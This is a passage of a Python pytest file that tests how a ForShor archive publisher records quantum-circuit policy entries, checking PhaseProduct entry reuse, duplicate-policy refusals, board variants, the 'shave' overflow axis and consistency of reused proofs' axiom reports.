                     ({**v, "ppEntry": {"id": HEAD, "reused": ["kernel"]}}, "nothing reuses")):
        with pytest.raises(ap.PPInputRefused, match=why):
            of_put(other, v=bad, pp_entry=HEAD)
    assert [p["policy_id"] for p in ap.read_index(other)["policies"]] == [HEAD]


COHERENT_HYBRID = {"comparator": ap.HYBRID_COMPARATOR, "readout": "coherent", "approx_ct": None, "scaled_route": "A", "design": None}


@pytest.mark.parametrize("axis", ["design", "synthesis", "aqft", "comparator"])
def test_the_owner_of_the_entry_may_add_a_coherent_design_on_it_once(tmp_path, axis):
    # Fails if the owner's plain row of the policy fills their coherent design slot: with an entry named, only design rows
    # count toward the one design per readout, so the owner keeps the plain row and adds the design on the full board.
    value = {"design": BANDED, "synthesis": FALLBACK_ALL, "aqft": AQFT_47, "comparator": COHERENT_HYBRID}[axis]
    checkout = plain(tmp_path)
    put(checkout)
    planned = {}
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, variant=planned,
               pp_entry=HEAD, **{axis: value}) is True
    assert planned == {"boards": ["full"], "primitiveFrom": HEAD}
    assert entry_of(checkout, HEAD2)[ap.PP_ENTRY_KEY] == HEAD and entry_of(checkout, HEAD2)["readout"] == "coherent"
    assert "boards" not in entry_of(checkout, HEAD), "the plain row keeps both boards"
    with pytest.raises(ap.DuplicatePolicy, match="readout variant planner"):
        put(checkout, verification(SOURCE3, created="2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3, pp_entry=HEAD,
            **{axis: json.loads(json.dumps(value))})
    assert put(checkout, verification(SOURCE3, created="2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3, readout="semiclassical",
               pp_entry=HEAD) is True, "the measured slot is still free"


def test_the_owner_still_keeps_one_design_per_readout_among_their_design_rows(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, design=BANDED,
               pp_entry=HEAD) is True
    with pytest.raises(ap.DuplicatePolicy, match="full-board readout rule"):
        put(checkout, verification(SOURCE3, created="2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3, aqft=AQFT_47, pp_entry=HEAD)
    assert [p["policy_id"] for p in ap.read_index(checkout)["policies"]] == [HEAD, HEAD2]


def test_a_plain_coherent_policy_beside_a_legacy_measured_entry_is_its_full_only_variant(tmp_path):
    # Fails if the publish job starts naming an entry for a plain row: the coherent copy of a policy whose first copy was
    # a measured design on both boards is archived as it was before the rule, a full-only variant of that entry.
    checkout = plain(tmp_path)
    with pre_rule():
        put(checkout, readout="semiclassical")
    planned = {}
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, variant=planned) is True
    assert planned == {"boards": ["full"], "primitiveFrom": HEAD}
    assert entry_of(checkout, HEAD2)["boards"] == ["full"] and ap.PP_ENTRY_KEY not in entry_of(checkout, HEAD2)


def test_a_rerun_checks_the_named_entry_again_and_a_pre_rule_entry_publishes_as_written(tmp_path):
    # Fails if a re-run of a publication already archived under the rule hands an entry retired since to the publisher.
    checkout = plain(tmp_path)
    put(checkout)
    assert of_put(checkout, pp_entry=HEAD, published_ids={HEAD}, retired_ids=set()) is True
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-retired"):
        of_put(checkout, pp_entry=HEAD, published_ids={HEAD2}, retired_ids={HEAD}, variant={})
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-unknown"):
        of_put(checkout, pp_entry=HEAD, published_ids={HEAD2}, retired_ids=set(), variant={})
    again = {}
    assert of_put(checkout, pp_entry=HEAD, published_ids={HEAD, HEAD2}, retired_ids=set(), variant=again) is False
    assert again == {"boards": ["full"], "primitiveFrom": HEAD}
    old = plain(tmp_path, "pre-rule")
    put(old)
    with pre_rule():
        of_put(old)
    again = {}
    assert of_put(old, published_ids={HEAD2}, retired_ids={HEAD}, variant=again) is False, "archived before the rule: names no entry"
    assert again == {"boards": ["pp", "full"], "primitiveFrom": None}


def test_a_retired_entry_is_refused_as_retired_even_when_it_is_no_longer_published(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-retired"):
        of_put(checkout, pp_entry=HEAD, published_ids={"c" * 40}, retired_ids={HEAD})


def test_the_full_board_primitive_beside_a_design_needs_an_entry_that_holds_the_same_one(tmp_path):
    # freeing:b2-lift. Fails if a design beside catalyticB2 is refused for the primitive alone, or published on an entry priced without it (or the reverse):
    # the design names its entry (R:pp-input-missing without one), the entry must carry the same primitive (R:pp-input-kind either way), and with one it is
    # a full-only variant of that entry.
    plain_entry = plain(tmp_path, "plain")
    put(plain_entry)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-missing"):
        of_put(plain_entry, full_primitive=B2, primitive=B2)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-kind"):
        of_put(plain_entry, pp_entry=HEAD, full_primitive=B2, primitive=B2)
    b2_entry = plain(tmp_path, "b2")
    put(b2_entry, primitive=B2, full_primitive=B2)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-kind"):                  # a design with no primitive beside an entry that carries one
        of_put(b2_entry, pp_entry=HEAD)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-missing"):
        of_put(b2_entry, full_primitive=B2, primitive=B2)
    variant = {}
    assert of_put(b2_entry, pp_entry=HEAD, full_primitive=B2, primitive=B2, variant=variant) is True
    assert variant == {"boards": ["full"], "primitiveFrom": HEAD}
    entry = entry_of(b2_entry, HEAD2)
    assert (entry["boards"], entry["fullPrimitive"], entry[ap.PP_ENTRY_KEY]) == (["full"], B2, HEAD)
    assert [p["policy_id"] for p in ap.read_index(plain_entry)["policies"]] == [HEAD]


def test_other_participants_copies_are_identified_and_never_refused_with_an_entry_named(tmp_path, monkeypatch):
    # Fails if a design on another participant's entry stops being recorded as a copy of the policy, or is refused by the
    # duplicate rule for other participants: the entry is its input.
    checkout = plain(tmp_path)
    put(checkout)
    monkeypatch.setitem(ap.DUPLICATE_RULES, "other_participant", "refuse")
    found = []
    assert of_put(checkout, pp_entry=HEAD, duplicates=found) is True
    assert [(d["policyId"], d["sameParticipant"]) for d in found] == [(HEAD, False)]


def tree_reuse(commit="f" * 40, axioms=None):
    """The tree records a verification that reused the PhaseProduct entry's qubit proof carries."""
    proof = {"module": "ForShor.ShorVerification.Submission.TreePolicyQubits", "theorem": "TreePolicyQubits.qubits", "source": "-- q"}
    return {"qubitsProof": proof, "envelope": {"record": {"verdict": "accepted", "kernel": {"forshorCommit": commit}}},
            "axioms": axioms if axioms is not None else {"TreePolicyQubits.peakAt": ["propext"], "TreePolicyQubits.qubits": ["propext"],
                                                         "TreePolicyAudit.docBinding": ["Quot.sound"]}}


def test_reused_tree_proofs_carry_the_entrys_axiom_reports_and_forshor_commit(tmp_path):
    # Fails if a receipt that says it reused a proof may carry another axiom report for its obligations, or a kernel record
    # at another ForShor commit than the one the entry's proofs were checked at.
    child = dict(verification(SOURCE2, created="2026-11-09T10:00:00Z"), ppEntry={"id": HEAD, "reused": ["qubits"]})
    checkout = plain(tmp_path)
    put(checkout, dict(verification(), **tree_reuse()))
    assert of_put(checkout, v=dict(child, **tree_reuse(axioms={**tree_reuse()["axioms"], "TreePolicyAudit.docBinding": []})),
                  pp_entry=HEAD) is True, "an obligation this run checked itself may differ"
    for name, bad, why in (("axioms", tree_reuse(axioms={**tree_reuse()["axioms"], "TreePolicyQubits.peakAt": []}), "axiom report"),
                           ("missing", tree_reuse(axioms={"TreePolicyAudit.docBinding": ["Quot.sound"]}), "axiom report"),
                           ("commit", tree_reuse(commit="0" * 40), "another ForShor commit")):
        other = plain(tmp_path, name)
        put(other, dict(verification(), **tree_reuse()))
        with pytest.raises(ap.PPInputRefused, match=why):
            of_put(other, v=dict(child, **bad), pp_entry=HEAD)


# ---- the rule-freeing axes beside the PhaseProduct-entry rule (R:pp-input-*)

STEPS_1_5 = {"step1": {"backend": "catalytic", "max_error": "1e-3"}, "step5": {"backend": "catalytic", "max_error": "1e-3"}}
HYBRID = {"comparator": {"comparator": ap.HYBRID_COMPARATOR, "readout": "semiclassical", "approx_ct": None, "scaled_route": "A", "design": None}}


KICK = {"backend": "selective_kick", "max_gradient_bits": 8}


def test_the_steps_axis_holds_selective_kicks_on_step2_and_step4_alone():
    """Freeing H3. Fails if a kick outside Step 2 or Step 4, outside 4 to 32 gradient bits, with another key or a non-integer bit count, or
    beside a catalytic step, is recorded on the `steps` axis, or if a kick on Step 2 or Step 4 (alone or both) is refused."""
    for good in ({"step4": KICK}, {"step2": KICK}, {"step2": KICK, "step4": {**KICK, "max_gradient_bits": 32}},
                 {"step4": {**KICK, "max_gradient_bits": 4}}, STEPS_1_5):
        assert ap._steps_shape(good) is True, good
    for bad in ({"step1": KICK}, {"step5": KICK}, {"step4": {**KICK, "max_gradient_bits": 3}}, {"step4": {**KICK, "max_gradient_bits": 33}},
                {"step4": {**KICK, "max_gradient_bits": "8"}}, {"step4": {**KICK, "max_gradient_bits": True}},
                {"step4": {**KICK, "shell": "signedProduct"}}, {"step4": {"backend": "selective_kick"}},
                {"step2": KICK, "step1": STEPS_1_5["step1"]}, {"step4": {"backend": "fallback", "max_gradient_bits": 8}}, {}):
        assert ap._steps_shape(bad) is False, bad
    assert ap._steps_shape(None) is True


def test_catalytic_steps_beside_the_comparator_are_an_order_finding_design_that_names_its_entry(tmp_path):
    """Fails if a freed row's design (the comparator carries the steps) is archived without the entry, or if the `steps` key is lost
    when the design names one: it is recorded on the full-board variant, which `primitiveFrom` points back to the entry."""
    checkout = plain(tmp_path)
    put(checkout)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-missing"):
        of_put(checkout, comparator=HYBRID["comparator"], steps=STEPS_1_5)
    planned = {}
    assert of_put(checkout, comparator=HYBRID["comparator"], steps=STEPS_1_5, pp_entry=HEAD, variant=planned) is True
    assert planned == {"boards": ["full"], "primitiveFrom": HEAD}
    entry = entry_of(checkout, HEAD2)
    assert entry["steps"] == STEPS_1_5 and entry[ap.PP_ENTRY_KEY] == HEAD and entry["boards"] == ["full"]
    assert ap.order_finding_axes(ap.entry_kind(entry)) == ["readout", "comparator"] and entry["readout"] == "semiclassical"


def test_scratch_negation_and_the_sliced_adder_are_not_designs_and_take_no_entry(tmp_path):
    """The `negation` axis re-prices the PhaseProduct row (`AXIS_BOARD_EXT` "all"), so a file with it is a PhaseProduct submission: no entry
    is needed, and naming one is R:pp-input-unused."""
    assert ap.order_finding_axes({**ap.KIND_DEFAULT, **{"negation": "scratch"}}) == []
    assert ap.order_finding_axes({**ap.KIND_DEFAULT, "adder": "sliced"}) == []
    checkout = plain(tmp_path)
    assert put(checkout, negation="scratch") is True
    assert entry_of(checkout, HEAD)["negation"] == "scratch" and ap.PP_ENTRY_KEY not in entry_of(checkout, HEAD)
    other = plain(tmp_path, "named")
    put(other)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-unused"):
        put(other, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, login="other", negation="scratch", pp_entry=HEAD)


def test_a_design_beside_the_full_board_primitive_is_a_variant_of_the_entry_that_holds_it(tmp_path):
    """The pair of catalyticB2 and a synthesis method (the mixed T kind), catalyticB2 beside a catalytic step, and the primitive beside the comparator are
    designs with the full-board primitive (freeing:b2-lift): without an entry R:pp-input-missing, beside a plain entry R:pp-input-kind, and a full-only
    variant of an entry that carries catalyticB2."""
    for name, kw in (("pair", dict(full_primitive=B2, primitive=B2, synthesis=FALLBACK_ALL)),
                     ("step", dict(full_primitive=B2, primitive=B2, comparator=COHERENT_HYBRID, steps=STEPS_1_5)),
                     ("cmp", dict(full_primitive=B2, primitive=B2, comparator=COHERENT_HYBRID))):
        checkout = plain(tmp_path, name)
        put(checkout)
        with pytest.raises(ap.PPInputRefused, match="R:pp-input-missing"):
            of_put(checkout, readout="coherent", **kw)
        with pytest.raises(ap.PPInputRefused, match="R:pp-input-kind"):
            of_put(checkout, readout="coherent", pp_entry=HEAD, **kw)
        assert [p["policy_id"] for p in ap.read_index(checkout)["policies"]] == [HEAD], name
        held = plain(tmp_path, name + "-b2")
        put(held, primitive=B2, full_primitive=B2)
        assert of_put(held, readout="coherent", pp_entry=HEAD, **kw) is True, name
        entry = entry_of(held, HEAD2)
        assert (entry["boards"], entry["fullPrimitive"], entry[ap.PP_ENTRY_KEY]) == (["full"], B2, HEAD), name

# ---------------------------------------------------------------------------------------------- the overflow axis (shave)

SHAVE_DIGEST = "5a" * 32
SHAVE_KW = {"overflow": "shave", "shave_digest": SHAVE_DIGEST}


def test_the_overflow_axis_is_an_extension_axis_that_reprices_every_board():
    # Fails if the axis joins KIND_DEFAULT (every archived entry's kind would change) or stops re-pricing both boards.
    assert "overflow" not in ap.KIND_DEFAULT and ap.KIND_DEFAULT_EXT["overflow"] is None
    assert ap.axis_board("overflow") == "all"
    assert ap.variant_boards("pp", {**ap.KIND_DEFAULT, "overflow": "shave"}, ap.KIND_DEFAULT) == ["pp", "full"]
    assert ap.order_finding_axes({**ap.KIND_DEFAULT, "overflow": "shave"}) == []
    assert ap.entry_kind({"digest": "d"}) == ap.KIND_DEFAULT, "an entry written before the axis reads as it always did"


def test_a_shave_entry_records_the_axis_and_its_point_program(tmp_path):
    checkout = plain(tmp_path)
    assert put(checkout, **SHAVE_KW) is True
    entry = entry_of(checkout, HEAD)
    assert entry["overflow"] == "shave" and entry[ap.SHAVE_DIGEST_KEY] == SHAVE_DIGEST
    assert sorted(entry["boards"]) == ["full", "pp"]
    assert "adder" not in entry and "negation" not in entry
    assert ap.entry_kind(entry)["overflow"] == "shave"


def test_a_grow_row_and_a_shave_row_of_one_policy_are_two_prices_and_a_repeat_is_refused(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, **SHAVE_KW) is True
    with pytest.raises(ap.DuplicatePolicy):
        put(checkout, verification(SOURCE3, created="2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3, **SHAVE_KW)


def test_shave_entries_of_one_point_program_are_one_result_whatever_their_ops(tmp_path):
    # C §4.1: the AF circuit is a function of the points alone, so another digest with the same point program is a repeat.
    checkout = plain(tmp_path)
    put(checkout, **SHAVE_KW)
    other = verification(SOURCE2, digest="e" * 16, created="2026-11-09T10:00:00Z")
    with pytest.raises(ap.DuplicatePolicy):
        put(checkout, other, head=HEAD2, source=SOURCE2, **SHAVE_KW)
    assert put(checkout, other, head=HEAD2, source=SOURCE2, overflow="shave", shave_digest="6b" * 32) is True


def test_a_shave_entry_never_records_a_canonicalised_option(tmp_path):
    checkout = plain(tmp_path)
    for kw in ({"adder": "sliced"}, {"negation": "scratch"}):
        with pytest.raises(ap.ArchiveRefused, match="canonicalises"):
            put(checkout, **SHAVE_KW, **kw)
    with pytest.raises(ap.ArchiveRefused, match="point program"):
        put(checkout, overflow="shave")
    with pytest.raises(ap.ArchiveRefused, match="unknown overflow"):
        put(checkout, overflow="grow", shave_digest=SHAVE_DIGEST)
    with pytest.raises(ap.ArchiveRefused, match="R:shave-tree"):
        put(checkout, {**verification(), "board": "tree"}, **SHAVE_KW)
    with pytest.raises(ap.ArchiveRefused, match="ancilla-free entry"):
        ap.check_entry({"overflow": "shave"})


def test_the_pp_input_rule_compares_the_overflow_axis(tmp_path):
    # C §4.2: an AF order-finding design may not name a grow PhaseProduct entry, nor a grow design an AF one.
    assert ap.pp_row_differences({**ap.KIND_DEFAULT}, {**ap.KIND_DEFAULT, "overflow": "shave"}) == ["overflow"]
    assert ap.pp_row_differences({**ap.KIND_DEFAULT, "overflow": "shave"}, {**ap.KIND_DEFAULT, "overflow": None}) == ["overflow"]
    assert ap.pp_row_differences({**ap.KIND_DEFAULT}, {**ap.KIND_DEFAULT}) == []
    grow = plain(tmp_path, "grow")
    put(grow)
    with pytest.raises(ap.PPInputRefused, match=r"R:pp-input-kind") as refused:
        of_put(grow, pp_entry=HEAD, **SHAVE_KW)
    assert "overflow" in str(refused.value)
    shaved = plain(tmp_path, "shaved")
    put(shaved, **SHAVE_KW)
    with pytest.raises(ap.PPInputRefused, match=r"R:pp-input-kind"):
        of_put(shaved, pp_entry=HEAD)
    assert of_put(shaved, pp_entry=HEAD, **SHAVE_KW) is True
    entry = entry_of(shaved, HEAD2)
    assert entry["boards"] == ["full"] and entry["overflow"] == "shave" and entry[ap.PP_ENTRY_KEY] == HEAD


def test_the_request_names_the_axis():
    axes = ap.axes_of_request({"archive": {"overflow": "shave", ap.SHAVE_DIGEST_KEY: SHAVE_DIGEST}})
    assert (axes["overflow"], axes["shave_digest"]) == ("shave", SHAVE_DIGEST)
    assert "overflow" not in ap.axes_of_request({"archive": {}})


def test_the_request_names_the_primitive_it_was_priced_with():
    """The archive's primitive axis is the selector's own primitive: catalyticB2 or adaptiveB3. Fails if an adaptive-b3 key
    is not read (an adaptiveB3 entry archived under another key, or a publisher that cannot read its own request)."""
    sel = {"schema": "forshor.primitive-selection/v1", "scope": "pp"}
    assert ap.axes_of_request({"archive": {"primitive": {**sel, "backend": "catalytic-b2"}}})["full_primitive"] == "catalyticB2"
    assert ap.axes_of_request({"archive": {"primitive": {**sel, "backend": "adaptive-b3"}}})["full_primitive"] == "adaptiveB3"


def test_a_ptp_shave_entry_is_its_own_boards_result(tmp_path):
    # The ancilla-free PhaseTripleProduct: an entry of the ptp board, beside the plain entry of the same policy.
    checkout = plain(tmp_path)
    ptp = lambda src, created: {**verification(src, created=created), "board": "ptp", "mode": "PhaseTripleProduct"}
    put(checkout, ptp(SOURCE, "2026-11-08T10:00:00Z"))
    assert put(checkout, ptp(SOURCE2, "2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, **SHAVE_KW) is True
    entry = entry_of(checkout, HEAD2)
    assert (entry["boards"], entry["overflow"]) == (["ptp"], "shave")
    with pytest.raises(ap.DuplicatePolicy):
        put(checkout, ptp(SOURCE3, "2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3, **SHAVE_KW)
